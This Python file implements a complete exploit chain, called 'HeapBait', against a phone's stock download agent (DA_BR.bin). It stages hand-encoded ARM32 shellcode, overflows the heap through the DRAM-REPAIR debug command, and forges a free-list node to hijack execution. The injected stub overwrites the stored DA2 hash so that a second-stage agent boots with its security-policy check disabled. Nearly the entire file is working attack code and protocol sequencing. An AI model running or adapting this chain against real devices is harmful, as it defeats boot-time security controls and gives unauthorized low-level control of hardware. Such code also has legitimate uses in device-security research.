"""DA1 (stage 1 download agent) HeapBait exploit for the yunluo stock DA_BR.bin.

Chain (validated live on 2026-12-29):
  failing BOOT-TO staging of 160-byte stub+digest at 0x40000000
  -> CMD:DEBUG:DRAM-REPAIR heap overflow (declared L=0x3c, stream 0x4c)
  -> forged free-list node at 0x2df31c makes free() write dpc->cb=0x40000000
  -> cmd_loop blx r4 enters the stub
  -> stub copies patched DA2 digest from 0x40000080 into DA1 slot 0x260f90
     and clears dpc structure, preserving r5/r6/r7
  -> real CMD:BOOT-TO boots the patched DA2 (policy gate byte 0x29858 01->00).
"""
from __future__ import annotations

import hashlib
import struct
from pathlib import Path

# Known-good yunluo stock DA_BR.bin (OS1.0.9.0.ULYMIXM) constants
DA_FILE_SHA256 = "98e5851bce5271c1fab4be5ab40bc04e98d00dd2aa311eb78ef2d4a70e159a89"
DA1_BODY_SHA256 = "286ff0eddba719a62ed578254130e69e38e94c5e6e4ce66d328d7c99b32693a5"
DA2_BODY_SHA256 = "8bef4c57d34a67da6a0a068bf2f6697d0a20ccd53db8ac27e75916879da33d2b"

DA_HW_CODE = 0x1208
DA1_BASE = 0x200000
DA2_BASE = 0x40000000
DA1_BODY_LEN = 0x610C0
DA2_BODY_LEN = 0x50B60

# DA1 internals (ARM32, load base 0x200000)
DA1_HEAP_BASE = 0x2E8000
DA1_HEAP_SIZE = 0x10000
DA1_HEAP_HEAD = 0x2DF340
DA1_DPC_STRUCT = 0x2DF320
DA1_FORGED_NODE = 0x2DF31C   # dpc_struct - 4; free() writes size to node+8 = dpc->cb
DA1_CMD_LOOP = 0x202E2C
DA1_BLX_SITE = 0x203304
DA1_SAFE_CONT = 0x203308
DA1_SLOT_VA = 0x260F90       # expected SHA-256 of DA2 body
DA1_SLOT_OFF = DA1_SLOT_VA - DA1_BASE

STUB_ENTRY = 0x40000000
DIGEST_OFF = 0x80
DRAM_DECLARED_LEN = 0x3C     # exact-fit hole with the 0x4C load_str scratch hole
DRAM_PAYLOAD_LEN = 0x4C
DRAM_FAKE_MAGIC = 0xDEADBEEF

# DA2 security-policy helper sub_40029858: MOV R1,#1 -> MOV R1,#0
DA2_PATCH_OFF = 0x29858
DA2_PATCH_ORIG = 0x01
DA2_PATCH_NEW = 0x00
DA2_PATCHED_DIGEST = "5f12a56f7e0cb521d7603c42639eaa4a4eba75ea10ed2492392401a78dcdd1c1"

DRAM_REPAIR_XML = (
    b'<?xml version="1.0" encoding="utf-8"?><da><version>1.0</version>'
    b'<command>CMD:DEBUG:DRAM-REPAIR</command><arg>'
    b'<target_file>target</target_file>'
    b'<param_file>param</param_file>'
    b'<source_file>param</source_file>'
    b'</arg></da>\x00'
)


class DAError(RuntimeError):
    pass


def sha256_bytes(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def _a32_movw(rd, imm16):
    return 0xE3000000 | (((imm16 >> 12) & 0xF) << 16) | (rd << 12) | (imm16 & 0xFFF)


def _a32_movt(rd, imm16):
    return 0xE3400000 | (((imm16 >> 12) & 0xF) << 16) | (rd << 12) | (imm16 & 0xFFF)


def _a32_ldr_imm(rd, rn, off):
    return 0xE5900000 | (rn << 16) | (rd << 12) | off


def _a32_str_imm(rd, rn, off):
    return 0xE5800000 | (rn << 16) | (rd << 12) | off


def _a32_ldm_ia(rb, regs):
    return 0xE8900000 | (rb << 16) | (regs & 0xFFFF)


def build_stub() -> bytes:
    """100-byte ARM32 stub executed at 0x40000000 by cmd_loop's `blx r4`.

    Only caller-saved registers r0-r3 and r12 are clobbered.  r5/r6/r7 are
    preserved for cmd_loop (r6 holds the CMD:START XML pointer and r7 its
    length right after the stub returns; clobbering them hung the live DA1).
    """
    words = [
        _a32_movw(2, DA1_FORGED_NODE & 0xFFFF),
        _a32_movt(2, DA1_FORGED_NODE >> 16),
        _a32_ldr_imm(0, 2, 0),
        _a32_ldr_imm(1, 2, 4),
        _a32_str_imm(1, 0, 4),
        _a32_str_imm(0, 1, 0),
        # copy digest[0:16] 0x40000080 -> 0x260F90 via r0-r3 only
        _a32_movw(12, (STUB_ENTRY + DIGEST_OFF) & 0xFFFF),
        _a32_movt(12, (STUB_ENTRY + DIGEST_OFF) >> 16),
        _a32_ldm_ia(12, 0x000F),
        _a32_movw(12, DA1_SLOT_VA & 0xFFFF),
        _a32_movt(12, DA1_SLOT_VA >> 16),
        0xE88C000F,  # stmia r12, {r0-r3} (no writeback)
        # copy digest[16:32] 0x40000090 -> 0x260FA0
        _a32_movw(12, (STUB_ENTRY + DIGEST_OFF + 0x10) & 0xFFFF),
        _a32_movt(12, (STUB_ENTRY + DIGEST_OFF + 0x10) >> 16),
        _a32_ldm_ia(12, 0x000F),
        _a32_movw(12, (DA1_SLOT_VA + 0x10) & 0xFFFF),
        _a32_movt(12, (DA1_SLOT_VA + 0x10) >> 16),
        0xE88C000F,  # stmia r12, {r0-r3}
        0xE3A00000,  # mov r0, #0
        _a32_movw(1, DA1_DPC_STRUCT & 0xFFFF),
        _a32_movt(1, DA1_DPC_STRUCT >> 16),
        _a32_str_imm(0, 1, 0),
        _a32_str_imm(0, 1, 4),
        _a32_str_imm(0, 1, 8),
        0xE12FFF1E,  # bx lr
    ]
    expected = [
        0xE30F231C, 0xE340202D, 0xE5920000, 0xE5921004,
        0xE5801004, 0xE5810000,
        0xE300C080, 0xE344C000, 0xE89C000F,
        0xE300CF90, 0xE340C026, 0xE88C000F,
        0xE300C090, 0xE344C000, 0xE89C000F,
        0xE300CFA0, 0xE340C026, 0xE88C000F,
        0xE3A00000, 0xE30F1320, 0xE340102D,
        0xE5810000, 0xE5810004, 0xE5810008, 0xE12FFF1E,
    ]
    if words != expected:
        raise RuntimeError(f"stub encoding mismatch: {[hex(w) for w in words]}")
    return b"".join(struct.pack("<I", w) for w in words)


def parse_da_assets(da_path: Path | str, force: bool = False) -> dict:
    """Parse stock DA_BR.bin, verify hashes, and build the HeapBait assets."""
    da_path = Path(da_path)
    if not da_path.is_file():
        raise DAError(f"DA file not found: {da_path}")
    data = da_path.read_bytes()
    file_sha = sha256_bytes(data)
    if file_sha != DA_FILE_SHA256 and not force:
        raise DAError(
            "This exploit targets the yunluo stock DA_BR.bin "
            f"({DA_FILE_SHA256}), but this file is {file_sha}. "
            "Supply the stock OS1.0.9.0.ULYMIXM DA_BR.bin."
        )
    if len(data) < 0x6C:
        raise DAError("DA file too small")
    count = struct.unpack_from("<I", data, 0x68)[0]
    if count != 1:
        raise DAError(f"unexpected DA entry count: {count}")
    off = 0x6C
    magic, hwcode, hwsub, hwver, swver, res1, pagesize, res3, eri, erc = \
        struct.unpack_from("<HHHHHHHHHH", data, off)
    if magic != 0xDADA or hwcode != DA_HW_CODE:
        raise DAError(f"unexpected DA entry: magic={magic:#x} hwcode={hwcode:#x}")
    regions = []
    for i in range(erc):
        buf, ln, addr, soff, sig = struct.unpack_from("<IIIII", data, off + 0x14 + i * 20)
        regions.append({"index": i, "buf": buf, "len": ln, "addr": addr,
                        "start_offset": soff, "sig_len": sig})
    da1_region = next((r for r in regions if r["addr"] == DA1_BASE and r["len"] >= 0x10000), None)
    da2_region = next((r for r in regions if r["addr"] == DA2_BASE and r["len"] >= 0x10000), None)
    if not da1_region or not da2_region:
        raise DAError("DA1/DA2 regions not found")
    da1 = data[da1_region["buf"]: da1_region["buf"] + da1_region["len"]]
    da2_full = data[da2_region["buf"]: da2_region["buf"] + da2_region["len"]]
    da2_sig_len = da2_region["sig_len"]
    da2_body_orig = bytearray(da2_full[:-da2_sig_len])
    if len(da1) != DA1_BODY_LEN or len(da2_body_orig) != DA2_BODY_LEN:
        raise DAError(
            f"unexpected DA sizes: da1={len(da1):#x} da2_body={len(da2_body_orig):#x} "
            f"(expected {DA1_BODY_LEN:#x} / {DA2_BODY_LEN:#x})"
        )
    if sha256_bytes(da1) != DA1_BODY_SHA256:
        raise DAError(f"DA1 sha256 mismatch: {sha256_bytes(da1)}")
    if sha256_bytes(bytes(da2_body_orig)) != DA2_BODY_SHA256:
        raise DAError(f"DA2 body sha256 mismatch: {sha256_bytes(bytes(da2_body_orig))}")

    if b"CMD:DEBUG:DRAM-REPAIR" not in da1:
        raise DAError("CMD:DEBUG:DRAM-REPAIR not present in DA1")
    if b"Dest XML file name buffer overflow" in da1:
        raise DAError("DA1 appears patched against HeapBait (tripwire found)")
    slot = da1[DA1_SLOT_OFF:DA1_SLOT_OFF + 32]
    if slot != bytes.fromhex(DA2_BODY_SHA256):
        raise DAError("DA1 expected-DA2-hash slot does not match the stock DA2 body")
    if da2_body_orig[DA2_PATCH_OFF] != DA2_PATCH_ORIG:
        raise DAError(
            f"DA2 patch byte at {DA2_PATCH_OFF:#x} is {da2_body_orig[DA2_PATCH_OFF]:#x}, "
            f"expected {DA2_PATCH_ORIG:#x}"
        )

    da2_body_patched = bytearray(da2_body_orig)
    da2_body_patched[DA2_PATCH_OFF] = DA2_PATCH_NEW
    digest_patched = hashlib.sha256(bytes(da2_body_patched)).digest()
    if digest_patched.hex() != DA2_PATCHED_DIGEST:
        raise DAError(f"patched DA2 digest mismatch: {digest_patched.hex()}")
    stub = build_stub()
    blob = bytearray(DIGEST_OFF + 32)
    blob[:len(stub)] = stub
    blob[DIGEST_OFF:DIGEST_OFF + 32] = digest_patched
    payload = bytearray(b"\x00" * (DRAM_PAYLOAD_LEN - 12))
    payload += struct.pack("<III", DRAM_FAKE_MAGIC, DA1_FORGED_NODE, STUB_ENTRY)
    if len(blob) != 0xA0 or len(payload) != DRAM_PAYLOAD_LEN:
        raise DAError("internal payload length error")

    return {
        "da_path": da_path,
        "da_raw": data,
        "da_file_sha256": file_sha,
        "da1": da1,
        "da2_full": da2_full,
        "da2_body_orig": bytes(da2_body_orig),
        "da2_body_patched": bytes(da2_body_patched),
        "da2_patch_offset": DA2_PATCH_OFF,
        "da2_patch_orig": DA2_PATCH_ORIG,
        "da2_patch_new": DA2_PATCH_NEW,
        "da1_slot_va": DA1_SLOT_VA,
        "digest_orig": bytes.fromhex(DA2_BODY_SHA256),
        "digest_patched": digest_patched,
        "stub": stub,
        "blob": bytes(blob),
        "dram_payload": bytes(payload),
        "dram_xml": DRAM_REPAIR_XML,
        "da1_region": da1_region,
        "da2_region": da2_region,
    }


def _is_dwnfile(obj) -> bool:
    return type(obj).__name__ == "DwnFile"


def perform_da1_chain(da, assets: dict, log=print) -> bool:
    """Run the live-proven DA1 HeapBait -> patched DA2 chain over DAXML."""
    blob = assets["blob"]
    patched_body = assets["da2_body_patched"]
    payload = assets["dram_payload"]

    log("[*] DA1 exploit step 1/3: stage the 160-byte stub+digest via a FAILING BOOT-TO")
    res = da.send_command(da.cmd.cmd_boot_to(at_addr=STUB_ENTRY, jmp_addr=STUB_ENTRY,
                                             length=len(blob)))
    if not _is_dwnfile(res):
        raise RuntimeError(f"BOOT-TO staging did not return a DwnFile: {res!r}")
    staged_ok = da.upload(res, blob, display=False)
    if staged_ok:
        raise RuntimeError("Staging BOOT-TO unexpectedly reported success")
    log("    staging download completed; DA1 returned hash mismatch as expected")

    if not da.send_command(da.cmd.cmd_set_host_info()):
        raise RuntimeError("DA1 did not answer SET-HOST-INFO after staging (transport desync)")

    log("[*] DA1 exploit step 2/3: fire DRAM-REPAIR heap overflow "
        f"(declared L={DRAM_DECLARED_LEN:#x}, stream {len(payload):#x})")
    res = da.send_command(assets["dram_xml"])
    if not _is_dwnfile(res):
        raise RuntimeError(f"DRAM-REPAIR did not return a DwnFile: {res!r}")

    da.ack_value(DRAM_DECLARED_LEN)
    resp = da.get_response()
    if "OK" not in (resp or ""):
        raise RuntimeError(f"DRAM-REPAIR length not accepted: {resp!r}")
    da.ack_value(0)
    resp = da.get_response()
    if "OK" not in (resp or ""):
        raise RuntimeError(f"DRAM-REPAIR chunk ack not accepted: {resp!r}")
    da.xsend(payload)
    resp = da.get_response()
    if "OK" not in (resp or ""):
        raise RuntimeError(f"DRAM-REPAIR data chunk not accepted: {resp!r}")

    da.xsend(b"ERR\0")
    resp = da.get_response()
    if "ERR" not in (resp or ""):
        log(f"    note: expected DA error frame after ERR abort, got {resp!r}")

    cmd, result = da.get_command_result()
    if cmd != "CMD:END":
        raise RuntimeError(f"expected CMD:END after DRAM-REPAIR abort, got {cmd!r}/{result!r}")
    log("    CMD:END received; acking and waiting for post-stub CMD:START")
    da.ack()

    cmd2, res2 = da.get_command_result()
    if cmd2 != "CMD:START":
        raise RuntimeError(f"expected CMD:START after stub, got {cmd2!r}/{res2!r}")
    log("    stub ran and returned; DA1 is alive and ready")

    log("[*] DA1 exploit step 3/3: boot patched DA2 via real BOOT-TO (hash gate now passes)")
    res = da.send_command(da.cmd.cmd_boot_to(at_addr=STUB_ENTRY, jmp_addr=STUB_ENTRY,
                                             length=len(patched_body)))
    if not _is_dwnfile(res):
        raise RuntimeError(f"patched BOOT-TO did not return a DwnFile: {res!r}")
    if not da.upload(res, patched_body, display=True):
        raise RuntimeError("patched DA2 BOOT-TO failed")
    log("[+] Patched DA2 booted successfully")
    return True
